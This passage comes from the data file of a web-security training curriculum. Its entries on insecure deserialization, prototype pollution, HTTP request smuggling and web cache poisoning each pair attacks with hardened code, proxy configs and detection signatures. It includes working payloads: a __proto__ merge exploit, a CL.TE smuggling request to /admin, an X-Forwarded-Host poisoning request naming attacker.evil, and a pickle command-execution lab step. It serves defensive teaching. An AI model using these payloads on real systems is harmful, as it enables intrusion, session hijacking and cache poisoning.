          "ViewState is MAC-protected, but if the `machineKey` leaks (a copied sample key, a `web.config` read through path traversal, or a key reused across apps), an attacker can sign a ysoserial.net `LosFormatter` gadget payload that the server deserializes.",
        mitigation:
          "Rotate any exposed `machineKey`, generate unique keys per app, and never use keys from documentation. Keep ViewState MAC on (it is forced on since .NET 4.5.2). Migrate off `BinaryFormatter`, which is obsolete and throws by default in .NET 9 and later.",
        example:
          "Copying a sample `<machineKey validationKey=\"F9D1A2D3...\" />` from docs into `web.config` lets anyone mint valid ViewState MAC signatures for every app sharing that key.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy request inspection",
        signal:
          "Cookies, headers or bodies that contain serialization markers: `rO0AB` or hex `aced0005` (Java), `AAEAAAD/////` (.NET BinaryFormatter), `gASV` (Base64 pickle protocol 4), `O:<n>:\"` (PHP), or `H4sI` (gzip that may wrap them). False positive: legitimate Java RMI or legacy thick-client traffic, so baseline per endpoint.",
        example:
          "`header=Cookie prefix=rO0AB route=/api/prefs rule=Java_Serialized_Stream action=block` catches raw binary streams at the edge.",
      },
      {
        source: "Application logs",
        signal:
          "Spikes in HMAC verification failures per client, Java `ObjectInputFilter` `REJECTED` events (enable `jdk.serialFilter` logging), `InvalidClassException`, and Jackson `InvalidTypeIdException`. Each one is a tampering attempt, not a user error.",
        example:
          "`logger=java.io.serialization status=REJECTED class=java.util.PriorityQueue depth=4` records a blocked deserialization class.",
      },
      {
        source: "EDR / Falco process and DNS telemetry",
        signal:
          "A JVM, Python or PHP worker spawns `sh`, `cmd.exe` or `powershell`, or makes DNS lookups for random OAST domains. The ysoserial `URLDNS` probe causes exactly this lookup without running code.",
        example:
          "`proc=java dns_query=probe123.oast.example severity=high` flags unexpected out-of-band lookups initiated during request parsing.",
      },
      {
        source: "CI pipeline logs (SCA + Semgrep)",
        signal:
          "New findings for `pickle.loads`, `yaml.load`, `ObjectInputStream.readObject`, `enableDefaultTyping`, `TypeNameHandling.All`, or gadget-bearing libraries such as `commons-collections` 3.x. Fail the build on new sinks.",
        example:
          "`semgrep rule=python.lang.security.deserialization.pickle file=src/prefs.py line=7 severity=ERROR` blocks unsafe sinks before merge.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Exploit PortSwigger Insecure Deserialization labs (PHP POP chain, Java Apache Commons gadget, Ruby Marshal), then refactor a sample Python/Java endpoint to signed JSON.",
      tools: ["ysoserial", "phpggc", "Burp Suite Freddy", "Semgrep"],
      verificationSteps: [
        "Search codebase and HTTP traffic for 'rO0AB', 'pickle.loads', 'yaml.load', 'enableDefaultTyping', and 'unserialize('.",
        "Confirm modifying 1 byte in a signed JSON cookie triggers constant-time signature rejection before json.loads() runs.",
        "Run Semgrep deserialization ruleset across CI and confirm zero untrusted binary deserialization sinks remain.",
        "In a local lab container, send a harmless pickle payload that calls `os.system('touch /tmp/pwned')` to the vulnerable app and confirm the file appears. Send the same bytes to the hardened app and confirm it returns a signature error and no file is created.",
      ],
    },
    relatedIds: [16, 28, 81, 92, 115],
  },
  {
    id: 19,
    slug: "19-prototype-pollution",
    stageId: 1,
    title: "Prototype Pollution",
    type: "Offensive",
    difficulty: "Advanced",
    summary:
      "Inject properties into JavaScript object prototypes (__proto__) on the client or server. This can lead to DOM XSS, authorization bypass, or remote code execution.",
    mentalModel:
      "In JavaScript, objects inherit properties through their prototype chain (Object.prototype) unless they use a null prototype. When a recursive merge, deep clone, or query-string parser copies attacker keys like '__proto__' or 'constructor.prototype' without filtering, it mutates the shared Object.prototype. Every other object in the runtime inherits the polluted key when it reads a missing property. Authorization checks, template configs, and child_process options all read like that. One property injection can then cause DOM XSS, privilege escalation, or Remote Code Execution (RCE).",
    instantExamples: {
      small:
        "Deep-merging `{\"__proto__\":{\"isAdmin\":true}}` into a plain object makes `({}).isAdmin` evaluate to `true` across the entire JavaScript runtime.",
      tricky:
        "Blocking only `__proto__` or running Node with `--disable-proto=throw` still misses `constructor.prototype` traversal in recursive merge helpers.",
    },
    standards: [
      "OWASP Top 10:2025 A05 Injection",
      "OWASP ASVS 5.0 V15.3 Defensive Coding",
      "CWE-1321 Improperly Controlled Modification of Object Prototype Attributes",
    ],
    subtopics: [
      {
        title: "Client-Side Prototype Pollution to DOM XSS",
        explanation:
          "Query string or hash parsers (e.g., legacy jQuery deparam or custom URLSearchParams mappers) allow '?__proto__[transport_url]=data:,alert(1)'. Client libraries checking 'config.transport_url || defaultUrl' inherit the polluted value from Object.prototype and pass it to script.src or innerHTML sinks.",
        keyMechanism:
          "Pollute an optional config property on Object.prototype that a script/DOM gadget reads without Object.hasOwn() verification.",
        example:
          "When client code reads `config.transportUrl || defaultUrl`, an inherited `Object.prototype.transportUrl` overrides the fallback whenever the key is omitted.",
      },
      {
        title: "Server-Side Prototype Pollution to RCE & Auth Bypass",
        explanation:
          "In Node.js Express/Fastify APIs, deep merging req.body into user or config objects lets attackers set '__proto__.isAdmin = true' or pollute Node internals like 'shell' and 'env.NODE_OPTIONS' read by child_process.spawn/fork, achieving full server RCE.",
        keyMechanism:
          "Node.js child_process options objects inspect optional properties such as 'shell', 'execArgv', and 'env' via standard property lookup.",
        example:
          "Passing `{}` as an options object inherits any polluted property on `Object.prototype`, altering default runtime or authorization checks.",
      },
      {
        title: "Alternative Vectors: constructor.prototype & JSON.parse",
        explanation:
          "Blocking only the literal string '__proto__' is bypassed via 'constructor.prototype.isAdmin'. Furthermore, while JSON.parse('{\"__proto__\":{\"a\":1}}') creates an own property named '__proto__' safely, passing that parsed object into a naive recursive merge function triggers Object.prototype mutation.",
        keyMechanism:
          "Sanitize or reject '__proto__', 'constructor', and 'prototype' keys in all recursive assignment, clone, and path-setter helpers.",
        example:
          "`JSON.parse('{\"constructor\":{\"prototype\":{\"flag\":1}}}')` bypasses a `__proto__`-only filter when passed to an unsafe recursive merge.",
      },
      {
        title: "Structural Defenses: Map, Null Prototypes & Object.freeze",
        explanation:
          "Replacing dynamic plain-object dictionaries with JavaScript Map or Object.create(null) eliminates prototype chain inheritance for lookup tables. Validating JSON payloads with strict schemas (Zod) that strip unknown keys and freezing Object.prototype (or running Node with --disable-proto=throw) provides defense-in-depth.",
        keyMechanism:
          "Use Map / Object.create(null) for dynamic key-value stores, validate shapes with Zod, and use Object.hasOwn() before reading optional properties.",
        example:
          "`new Map().get('isAdmin')` and `Object.create(null).isAdmin` return `undefined` even if `Object.prototype` is mutated elsewhere.",
      },
    ],
    practicalExample: {
      title: "Recursive Merge Prototype Pollution and Null-Prototype / Zod Hardening",
      scenario:
        "A Node.js preferences endpoint merges JSON request bodies into an in-memory settings object before spawning a report generator.",
      vulnerableOrAttack: {
        language: "javascript",
        filename: "merge-vulnerable.js",
        code: `function deepMergeVulnerable(target, source) {
  for (const key of Object.keys(source)) {
    if (source[key] && typeof source[key] === "object") {
      if (!target[key]) target[key] = {};
      // Vulnerable: when key === "__proto__" or "constructor", target[key] points to Object.prototype
      deepMergeVulnerable(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

// Attack JSON payload:
// {"__proto__": {"isAdmin": true}}
// Gadgets that read optional options objects (for example child_process "shell" or "env") can escalate this to RCE
const userPrefs = {};
deepMergeVulnerable(userPrefs, JSON.parse('{"__proto__":{"isAdmin":true}}'));
console.log(({}).isAdmin); // true across the entire Node process!`,
        annotation:
          "Iterating Object.keys(source) visits the own '__proto__' property produced by JSON.parse and merges directly into target['__proto__'] (Object.prototype).",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "merge-hardened.ts",
        code: `import { z } from "zod";

const PrefsSchema = z
  .object({
    theme: z.enum(["light", "dark"]).optional(),
    locale: z.string().max(16).optional(),
  })
  .strict();

const FORBIDDEN_KEYS = new Set(["__proto__", "constructor", "prototype"]);

export function safeMerge(
  target: Record<string, unknown>,
  rawInput: unknown
): Map<string, unknown> {
  const parsed = PrefsSchema.parse(rawInput);
  // Map.get() never walks Object.prototype, unlike obj[key] on a plain object
  const result = new Map<string, unknown>(Object.entries(target));

  for (const [key, val] of Object.entries(parsed)) {
    if (FORBIDDEN_KEYS.has(key) || !Object.hasOwn(parsed, key)) continue;
    result.set(key, val);
  }
  return result;
}`,
        annotation:
          "Validates strict allowed keys with Zod before touching objects, blocks prototype-chain keys, and returns a Map immune to prototype lookup.",
      },
      walkthrough: [
        "JSON.parse preserves '__proto__' as an enumerable own property on the parsed object.",
        "In deepMergeVulnerable, target['__proto__'] resolves via getter to Object.prototype, so assigning target[key].isAdmin mutates every plain object in the V8 isolate.",
        "In safeMerge, Zod .strict() rejects unexpected keys including '__proto__' and 'constructor' at the trust boundary, and storing configuration in a Map decouples key lookups from Object.prototype.",
        "To verify, post `{\"__proto__\":{\"isAdmin\":true}}` to both versions in a local Node lab. After the vulnerable call, `({}).isAdmin` is `true`. After the hardened call, Zod throws `unrecognized_keys` and `({}).isAdmin` stays `undefined`.",
      ],
    },
    caveats: [
      {
        title: "Non-Destructive Server-Side Detection",
        detail:
          "Polluting Object.prototype in production with destructive keys can crash an application globally. Testers use safe probes like status code overrides (e.g., __proto__.status = 510) or JSON spaces formatting rather than RCE payloads during discovery.",
        example:
          "Overwriting `Object.prototype.toString` can immediately crash every active request in a Node worker, whereas a harmless `json spaces` probe stays reversible.",
      },
      {
        title: "Object.freeze(Object.prototype) Breaks Legacy Dependencies",
        detail:
          "Freezing Object.prototype stops mutation, but older polyfills or ORM libraries that monkey-patch prototypes at startup may fail if loaded after freezing.",
        example:
          "Calling `Object.freeze(Object.prototype)` before importing a legacy shim causes `TypeError: Cannot add property` during application startup.",
      },
      {
        title: "Node.js --disable-proto=throw Does Not Block constructor.prototype",
        detail:
          "The --disable-proto flag removes Object.prototype.__proto__ accessors, yet 'obj.constructor.prototype' remains reachable unless merge functions also block 'constructor' and 'prototype'.",
        example:
          "Under `node --disable-proto=throw`, `obj['__proto__']` throws while `obj['constructor']['prototype']` still resolves to `Object.prototype`.",
      },
    ],
    edgeCases: [
      {
        title: "Prototype Pollution Gadgets in Object.prototype vs Null-Prototype / Map",
        scenario:
          "An Express middleware builds an ACL lookup table using `const roles = {}` and checks `if (roles[userId]?.admin)`. Polluting `Object.prototype.admin = true` satisfies the check for every non-existent key, whereas `new Map()` or `Object.create(null)` returns `undefined`.",
        mitigation:
          "Always use `new Map()` or `Object.create(null)` for dynamic key-indexed dictionaries, and guard plain object property reads with `Object.hasOwn(obj, key)`.",
        example:
          "Looking up `roles['toString']` on a plain `{}` returns a truthy function from `Object.prototype`, while `new Map().get('toString')` returns `undefined`.",
      },
      {
        title: "for..in Loop Pollution Amplification",
        scenario:
          "Code using `for (const k in obj)` without `Object.hasOwn(obj, k)` iterates over polluted properties added to `Object.prototype` (when enumerable), injecting unintended keys into SQL builders or HTTP headers.",
        mitigation:
          "Use `Object.entries()` or `Object.keys()`, which enumerate own properties only, and avoid `for..in` on untrusted or unguarded objects.",
        example:
          "After an enumerable property is added to `Object.prototype`, `for (const k in headers)` emits that injected key on every outbound request.",
      },
      {
        title: "URL Query Parsers Creating Nested Objects",
        scenario:
          "Libraries like qs or body-parser extended mode expand `?constructor[prototype][polluted]=1` into nested objects before application code sees `req.query`.",
        mitigation:
          "Upgrade qs/lodash to patched versions that ignore prototype keys and disable extended query nesting where flat strings suffice.",
        example:
          "Sending `?constructor[prototype][test]=1` to an outdated `qs` parser constructs nested prototype keys directly inside `req.query`.",
      },
    ],
    detection: [
      {
        source: "WAF / API gateway request logs",
        signal:
          "Query strings or JSON bodies that contain `__proto__`, `constructor[prototype]`, `constructor.prototype` or a `prototype` key. Legitimate clients almost never send these. False positive: developer documentation or code-sharing features that store JavaScript text.",
        example:
          "`method=PATCH path=/api/prefs rule=Proto_Key_Detected match=\"__proto__\" status=400` logs a prototype-pollution probe.",
      },
      {
        source: "Application logs",
        signal:
          "Zod `unrecognized_keys` errors that list `__proto__` or `constructor`, and `ERR_PROTO_ACCESS` exceptions when Node runs with `--disable-proto=throw`. Both show active probing against a control that held.",
        example:
          "`code=unrecognized_keys keys=[\"__proto__\"] route=/api/prefs userId=u_91` confirms strict schema validation blocked the payload.",
      },
      {
        source: "Runtime canary / health check",
        signal:
          "A periodic in-process check that asserts `Object.getOwnPropertyNames(Object.prototype)` matches the startup snapshot and `({}).isAdmin === undefined`. Any drift means pollution already happened. Restart the worker and alert.",
        example:
          "`health=FAIL check=proto_canary unexpected_keys=[\"json spaces\"] action=recycle_worker` detects live prototype drift.",
      },
      {
        source: "Reverse proxy response logs",
        signal:
          "Unexpected HTTP 510 statuses or a sudden change in JSON response size for the same route. These are side effects of the non-destructive `status` and `json spaces` probes used to detect server-side pollution.",
        example:
          "`route=/api/profile status=510 baseline_status=200 bytes=1840 baseline_bytes=320` signals a status or formatting probe side effect.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger Client-Side and Server-Side Prototype Pollution labs (DOM XSS via gadget, privilege escalation, and child_process RCE).",
      tools: ["DOM Invader (Burp)", "Node.js --disable-proto", "Semgrep", "Zod"],
      verificationSteps: [
        "Run DOM Invader in Burp's embedded browser with Prototype Pollution enabled to detect client-side sources and DOM gadgets automatically.",
        "Send '{\"__proto__\":{\"json spaces\":10}}' to JSON endpoints and check whether response indentation changes (non-destructive server-side detection).",
        "Verify refactored endpoints reject '__proto__' and 'constructor' payloads with HTTP 400 and store dynamic lookups in Map.",
        "Run `npm audit` or an SCA tool and Semgrep's prototype-pollution rules in CI, and confirm no vulnerable `lodash`, `qs`, `minimist` or custom deep-merge helpers remain.",
      ],
    },
    relatedIds: [6, 17, 18, 25, 85],
  },
  {
    id: 20,
    slug: "20-http-request-smuggling-h2-tunneling",
    stageId: 1,
    title: "HTTP Request Smuggling & HTTP/2 Tunneling",
    type: "Offensive",
    difficulty: "Expert",
    summary:
      "Using differences in how the front-end proxy and the back-end server parse requests, to inject hidden requests, capture other users' traffic, bypass access controls, or poison caches.",
    mentalModel:
      "A web chain has a front-end proxy or CDN (content delivery network) before a back-end server. HTTP/1.1 marks body length in two ways: with the Content-Length header and with Transfer-Encoding: chunked. HTTP/2 is a binary protocol, but front-ends often downgrade it to HTTP/1.1 text. If the two hops disagree about where one request ends, an attacker can put a hidden request in front of the next user's request on the shared connection. That hidden request keeps the trust of the back-end connection, so it can bypass edge WAF (web application firewall) rules, steal cookies, or poison caches.",
    instantExamples: {
      small:
        "Sending both `Content-Length` and `Transfer-Encoding: chunked` causes a front-end and back-end that prioritize different headers to split one TCP stream at different offsets.",
      tricky:
        "Sending an HTTP/2 `POST` with a conflicting `content-length: 0` header still triggers H2.CL desync when a CDN downgrades upstream traffic to HTTP/1.1 without re-framing.",
    },
    standards: [
      "OWASP Top 10:2025 A02 Security Misconfiguration",
      "RFC 9112 HTTP/1.1 Message Syntax and Routing",
      "RFC 9113 HTTP/2 (Section 8.2.1 Field Validity)",
      "CWE-444 Inconsistent Interpretation of HTTP Requests",
    ],
    subtopics: [
      {
        title: "CL.TE, TE.CL, and TE.TE Desynchronization",
        explanation:
          "In CL.TE, the front-end uses Content-Length while the back-end honors Transfer-Encoding: chunked; in TE.CL, the reverse occurs. In TE.TE, both support chunked encoding, but obfuscated headers (e.g., 'Transfer-Encoding: xchunked' or line folding) cause one hop to ignore Transfer-Encoding and fall back to Content-Length.",
        keyMechanism:
          "Exploit differing parser leniency when both Content-Length and Transfer-Encoding are present in an HTTP/1.1 request.",
        example:
          "When a proxy honors `Content-Length` while the origin stops at chunk `0`, leftover body bytes remain queued in front of the next request on the socket.",
      },
      {
        title: "HTTP/2 Downgrade Smuggling (H2.CL & H2.TE)",
        explanation:
          "HTTP/2 frames explicitly define body length, making Content-Length and Transfer-Encoding redundant; however, proxies downgrading HTTP/2 to HTTP/1.1 often copy attacker-supplied 'content-length' or 'transfer-encoding' headers into the serialized HTTP/1.1 stream without re-computing or rejecting them.",
        keyMechanism:
          "Send an HTTP/2 request with an explicit mismatched content-length or transfer-encoding header that the back-end HTTP/1.1 server obeys.",
        example:
          "An HTTP/2 `DATA` frame carries its own exact length, yet copying a mismatched `content-length` header during HTTP/1.1 downgrade desynchronizes the origin.",
      },
      {
        title: "HTTP/2 CRLF Header Injection & Request Tunneling",
        explanation:
          "HTTP/2 binary headers can embed '\\r\\n' characters inside header names or values if the front-end fails to sanitize them before serializing to HTTP/1.1. Even when back-end connections are not shared across users (preventing cross-user smuggling), attackers tunnel internal requests inside a single connection to bypass front-end path rules or steal internal headers.",
        keyMechanism:
          "Inject '\\r\\n' inside an HTTP/2 header value to split a single HTTP/2 stream into two HTTP/1.1 requests at the origin.",
        example:
          "Binary HTTP/2 frames permit raw `\\r\\n` bytes unless explicitly rejected; serializing them to HTTP/1.1 turns one header into extra request lines.",
      },
      {
        title: "End-to-End HTTP/2 & Strict RFC 9112 Normalization",
        explanation:
          "Eliminating HTTP/2-to-HTTP/1.1 downgrades by speaking HTTP/2 end-to-end removes framing ambiguity entirely. Where HTTP/1.1 back-ends remain, proxies must reject ambiguous CL+TE combinations, strip invalid characters (CR/LF/NUL) from HTTP/2 headers, and close tainted connections.",
        keyMechanism:
          "Use HTTP/2 end-to-end to the origin, or enforce strict HTTP/1.1 header validation and disable connection reuse for ambiguous frames.",
        example:
          "Enabling `http2_protocol_options` on Envoy upstream clusters keeps binary framing end-to-end and eliminates HTTP/1.1 body-length ambiguity.",
      },
    ],
    practicalExample: {
      title: "CL.TE Request Smuggling Attack and Strict Proxy Validation",
      scenario:
        "A CDN forwards HTTP/1.1 requests over a shared keep-alive TCP socket to an origin server; the CDN trusts Content-Length while the origin prioritizes Transfer-Encoding: chunked.",
      vulnerableOrAttack: {
        language: "http",
        filename: "smuggle-clte.http",
        code: `POST / HTTP/1.1
Host: target.example
Connection: keep-alive
Content-Length: 37
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-Ignore: x`,
        annotation:
          "Lines end in CRLF. The front-end reads all 37 bytes per Content-Length and forwards them; back-end stops at chunk '0\\r\\n\\r\\n' and leaves 'GET /admin HTTP/1.1' queued to prefix the next user's request.",
      },
      hardenedOrDefense: {
        language: "yaml",
        filename: "envoy-strict-h2.yaml",
        code: `# Envoy edge proxy hardening: end-to-end HTTP/2 + strict RFC 9112 validation
static_resources:
  clusters:
    - name: backend_origin
      typed_extension_protocol_options:
        envoy.extensions.upstreams.http.v3.HttpProtocolOptions:
          "@type": type.googleapis.com/envoy.extensions.upstreams.http.v3.HttpProtocolOptions
          explicit_http_config:
            http2_protocol_options: {}
  listeners:
    - name: public_https
      filter_chains:
        - filters:
            - name: envoy.filters.network.http_connection_manager
              typed_config:
                "@type": type.googleapis.com/envoy.extensions.filters.network.http_connection_manager.v3.HttpConnectionManager
                http2_protocol_options:
                  allow_connect: false
                headers_with_underscores_action: REJECT_REQUEST
                stream_error_on_invalid_http_message: true`,
        annotation:
          "Forces HTTP/2 upstream connections (removing HTTP/1.1 framing ambiguity) and immediately terminates streams with malformed or conflicting headers.",
      },
      walkthrough: [
        "In smuggle-clte.http, the front-end sees Content-Length: 37 and forwards the entire body (including 'GET /admin HTTP/1.1') to the backend pool.",
        "The backend obeys Transfer-Encoding: chunked, terminates the first request at the zero-length chunk '0', and interprets 'GET /admin HTTP/1.1\\r\\nX-Ignore: x' as the start of a second request.",
        "When the next legitimate user sends a request down the same keep-alive socket, their headers (including Cookie or Authorization) get appended under 'X-Ignore: x', exposing or hijacking their session.",
        "In envoy-strict-h2.yaml, configuring explicit HTTP/2 upstream framing and strict message validation prevents ambiguous CL/TE and CRLF smuggling.",
      ],
    },
    caveats: [
      {
        title: "Request Smuggling Can Desync Your Own Test Traffic",
        detail:
          "Leaving partial requests on a shared production socket can capture live customer requests; use differential timing probes (pause-based or chunk-wait checks) and explicit target headers like 'Foo: bar' during authorized testing.",
        example:
          "Leaving a dangling `GET /admin HTTP/1.1` prefix on a shared keep-alive socket appends the next customer's `Cookie:` header; use `Foo: bar` or timing probes instead.",
      },
      {
        title: "HTTP/2 Front-End Does Not Guarantee Immunity",
        detail:
          "Most CDNs speak HTTP/2 to clients while silently downgrading to HTTP/1.1 to origins, making H2.CL and H2.TE common even on modern stacks.",
        example:
          "Seeing `HTTP/2 200` in browser DevTools only confirms client-to-CDN framing; the CDN-to-origin hop may still run HTTP/1.1.",
      },
      {
        title: "0.CL Desync and Response Queue Poisoning",
        detail:
          "In 0.CL the front-end treats the body as empty while the back-end waits for the Content-Length bytes. It was long seen as a deadlock, until 2025 PortSwigger research ('HTTP/1.1 Must Die') used early-response gadgets to make it exploitable. Response queue poisoning is a separate outcome: a complete smuggled request makes the back-end emit one extra response, so later responses on that connection go to the wrong client. Test for both, not only CL.TE.",
        example:
          "When one smuggled `GET /404 HTTP/1.1` yields two origin responses for one edge request, the next user fetching `GET /account` gets `404` while another caller receives their `200 /account`.",
      },
    ],
    edgeCases: [
      {
        title: "CL.TE vs TE.CL vs H2.CL Framing Ambiguity",
        scenario:
          "An AWS/Nginx proxy strips malformed Transfer-Encoding variations in HTTP/1.1, yet forwards an HTTP/2 request containing a conflicting `content-length` header verbatim over an HTTP/1.1 backend pipe (H2.CL).",
        mitigation:
          "Drop or reject HTTP/2 requests with explicit `transfer-encoding`, reject mismatched `content-length`, and migrate upstream links to HTTP/2.",
        example:
          "Sending an HTTP/2 `POST` with `content-length: 0` alongside a non-empty `DATA` frame exposes H2.CL downgrade mismatches immediately.",
      },
      {
        title: "Pause-Based Desync (CL.0) on Static Endpoints",
        scenario:
          "A server ignores Content-Length on endpoints like `/favicon.ico` or `/redirect` (treating the request as 0-body immediately) while the proxy forwards the body bytes, creating a CL.0 desync.",
        mitigation:
          "Ensure backend servers always consume or close the connection if unexpected body bytes arrive on endpoints that do not accept bodies.",
        example:
          "Sending `POST /static/logo.png` with a non-zero `Content-Length` causes a static handler that ignores the body to parse those bytes as the next HTTP request.",
      },
      {
        title: "H2 Request Tunneling via :path or Header CRLF",
        scenario:
          "When connections are NOT shared, injecting `\\r\\n` into an HTTP/2 header or `:path` pseudo-header splits a request inside a single backend tunnel to access `/internal` or reflect internal proxy headers.",
        mitigation:
          "Reject any HTTP/2 header name, value, or `:path` containing CR (`0x0d`), LF (`0x0a`), or NUL (`0x00`) at the edge proxy.",
        example:
          "An HTTP/2 `:path` or header value containing raw `0x0d 0x0a` bytes fails RFC 9113 validation and must trigger an immediate stream reset.",
      },
    ],
    detection: [
      {
        source: "Edge proxy / load balancer access logs",
        signal:
          "Requests that carry both `Content-Length` and `Transfer-Encoding`, obfuscated TE values (`xchunked`, leading space, tab, duplicate TE headers), or HTTP/2 requests that include `transfer-encoding`. Count edge 400s for these per client. False positive: a few broken legacy SDKs.",
        example:
          "`proxy=envoy status=400 reason=invalid_http_message headers=\"CL+TE\" src=198.51.100.7` captures blocked ambiguous framing.",
      },
      {
        source: "Origin access logs correlated with edge logs",
        signal:
          "Origin requests with no matching edge request ID, requests to edge-blocked paths such as `/admin`, or odd methods like `GPOST` (a classic artifact of a smuggled prefix merging with the next request). Join edge and origin logs on a forwarded request ID header.",
        example:
          "`origin_method=GPOST path=/ edge_req_id=missing status=405` signals a desynchronized prefix colliding with the next request method.",
      },
      {
        source: "Origin and APM error metrics",
        signal:
          "Bursts of 400, 405, 408 or upstream timeout errors on pooled keep-alive connections, and support tickets about users seeing another user's page. These are symptoms of response queue poisoning. Close and recycle upstream connections after any framing error.",
        example:
          "`metric=upstream_408_rate pool=origin-h1 value=18/min baseline=0.2/min` highlights stalled keep-alive sockets under desync testing.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger HTTP Request Smuggling labs (CL.TE, TE.CL, H2.CL, H2.TE, H2 CRLF tunneling, and CL.0) using Burp Suite HTTP Request Smuggler.",
      tools: ["Burp Suite Repeater", "HTTP Request Smuggler (BApp)", "smuggler.py", "Envoy / Nginx"],
      verificationSteps: [
        "Execute timing-based CL.TE and TE.CL differential probes in Burp Repeater with Content-Length auto-update disabled.",
        "Test HTTP/2 downgrade behavior by injecting an explicit 'content-length' mismatch and a '\\r\\n' inside a header value in Burp Inspector.",
        "Confirm edge proxy rejects conflicting CL+TE headers with HTTP 400 and speaks HTTP/2 cleanly to the upstream.",
        "Build a local lab with docker compose: an HAProxy or Nginx front-end in front of a deliberately lenient HTTP/1.1 back-end. Reproduce the CL.TE desync, then apply the strict config and rerun the HTTP Request Smuggler scan until it reports no findings.",
      ],
    },
    relatedIds: [12, 21, 22, 30],
  },
  {
    id: 21,
    slug: "21-web-cache-poisoning-deception",
    stageId: 1,
    title: "Web Cache Poisoning & Web Cache Deception",
    type: "Offensive",
    difficulty: "Advanced",
    summary:
      "Sending inputs the cache omits from its key, to store a malicious response for other users (poisoning), or tricking the cache into storing another user's private page (deception).",
    mentalModel:
      "A shared cache such as a CDN (content delivery network) sits in front of the origin server. The cache stores each response under a cache key, usually the scheme, host, and path. In web cache poisoning, an attacker changes an input that the key misses (an unkeyed input, such as the X-Forwarded-Host header) but that still changes the response. The cache then serves the attacker's payload to every later visitor. In web cache deception, the attacker tricks an authenticated user into opening a crafted URL that looks like a static file, such as /profile/x.css. The origin returns the user's private page, and the cache stores it as public.",
    instantExamples: {
      small:
        "Sending an unkeyed `X-Forwarded-Host: evil.example` poisons the cached `/home` response so later visitors receive links pointing to `evil.example`.",
      tricky:
        "An authenticated fetch of `/account/x.css` can trick an extension-based CDN into caching a private JSON or HTML response under a public cache key.",
    },
    standards: [
      "OWASP Top 10:2025 A02 Security Misconfiguration",
      "OWASP Top 10:2025 A01 Broken Access Control",
      "RFC 9111 HTTP Caching",
      "CWE-524 Use of Cache Containing Sensitive Information",
      "CWE-349 Acceptance of Extraneous Untrusted Data With Trusted Data",
    ],
    subtopics: [
      {
        title: "Unkeyed Header & Cookie Poisoning",
        explanation:
          "Origins often honor headers like X-Forwarded-Host, X-Host, X-Forwarded-Scheme, or X-Original-URL to build canonical links, script URLs, or redirects. When the CDN keys only on Host + URI, injecting an attacker domain into X-Forwarded-Host poisons the cached page for all users.",
        keyMechanism:
          "Discover unkeyed inputs with Param Miner using a cache-buster parameter (?cb=123) so live traffic is unaffected during probing.",
        example:
          "Probing `/home?cb=test1` with `X-Forwarded-Host: probe.example` isolates cache testing to one synthetic key without touching live traffic.",
      },
      {
        title: "Fat GET & Parameter Cloaking",
        explanation:
          "Caches typically omit request bodies on GET requests or strip UTM/analytics query parameters from the cache key. If the backend framework parses a body on a GET request (fat GET) or treats ';' differently from '&' (Ruby/Rails vs Python/CDN), attackers smuggle unkeyed parameters into the backend handler.",
        keyMechanism:
          "Exploit delimiter discrepancies (?utm_content=1;callback=evil) where the cache ignores utm_content while the backend splits on ';'.",
        example:
          "When a CDN strips `utm_content` up to `&` while the origin splits on `;`, a cloaked parameter after `;` alters the cached body under the clean key.",
      },
      {
        title: "Web Cache Deception via Path & Delimiter Normalization",
        explanation:
          "If a backend uses path prefixes or ignores suffixes after a delimiter (e.g., `/api/me;foo.js` or `/account/nonexistent.css`), the authenticated victim's browser receives their private JSON/HTML. Meanwhile, the CDN sees `.css` or `.js` and stores the personalized response under a public cache key.",
        keyMechanism:
          "Cache-control headers must never rely solely on file extensions; dynamic endpoints must explicitly emit Cache-Control: no-store, private.",
        example:
          "If the origin ignores a trailing `;x.css` matrix segment on `/api/me;x.css` while the CDN caches `*.css`, the private response becomes publicly retrievable.",
      },
      {
        title: "Vary Hardening & Explicit Cache Directives",
        explanation:
          "Preventing cache attacks requires stripping or ignoring untrusted forwarding headers at the edge, ensuring sensitive endpoints return 'Cache-Control: no-store, private', normalizing paths identically across CDN and origin, and pinning static caching rules strictly to immutable static asset prefixes (e.g., /static/).",
        keyMechanism:
          "Never cache authenticated responses; force Cache-Control: no-store on personalized routes and normalize path delimiters at the edge.",
        example:
          "Overwriting `X-Forwarded-Host` with `$host` and restricting `proxy_cache` to `/static/` stops both header poisoning and extension-based deception.",
      },
    ],
    practicalExample: {
      title: "Unkeyed X-Forwarded-Host Cache Poisoning and Edge Normalization",
      scenario:
        "A CDN caches '/home' keyed only on Host and path, while the origin server reads X-Forwarded-Host to construct an absolute script import URL.",
      vulnerableOrAttack: {
        language: "http",
        filename: "cache-poison-attack.http",
        code: `GET /home?cb=test123 HTTP/1.1
Host: app.example
X-Forwarded-Host: attacker.evil

# Vulnerable origin renders and CDN caches for 300s:
# HTTP/1.1 200 OK
# Cache-Control: public, max-age=300
# <script src="https://attacker.evil/assets/app.js"></script>`,
        annotation:
          "Because X-Forwarded-Host is absent from the CDN cache key, poisoning the entry without ?cb=test123 serves the attacker's script URL to every visitor.",
      },
      hardenedOrDefense: {
        language: "nginx",
        filename: "edge-cache-hardening.conf",
        code: `# Edge cache that never trusts client routing headers and only caches /static/
proxy_cache_path /var/cache/nginx keys_zone=edge:50m max_size=2g inactive=10m;

server {
  listen 443 ssl;
  http2 on;
  server_name app.example;
  ssl_certificate     /etc/nginx/tls/app.example.crt;
  ssl_certificate_key /etc/nginx/tls/app.example.key;

  # Overwrite (never pass through) headers the origin might reflect
  proxy_set_header Host              $host;
  proxy_set_header X-Forwarded-Host  $host;
  proxy_set_header X-Forwarded-Proto $scheme;
  proxy_set_header X-Host            "";
  proxy_set_header X-Original-URL    "";
  proxy_set_header X-Rewrite-URL     "";

  # Public cache only for immutable assets under one exact prefix
  location /static/ {
    proxy_cache edge;
    proxy_cache_key "$scheme$host$uri";
    proxy_cache_valid 200 1h;
    proxy_hide_header Set-Cookie;
    proxy_ignore_headers Set-Cookie;
    proxy_pass http://origin;
  }

  # Everything else is dynamic: never stored, whatever the extension
  location / {
    proxy_no_cache 1;
    proxy_cache_bypass 1;
    proxy_hide_header Cache-Control;
    add_header Cache-Control "no-store, private" always;
    proxy_pass http://origin;
  }
}`,
        annotation:
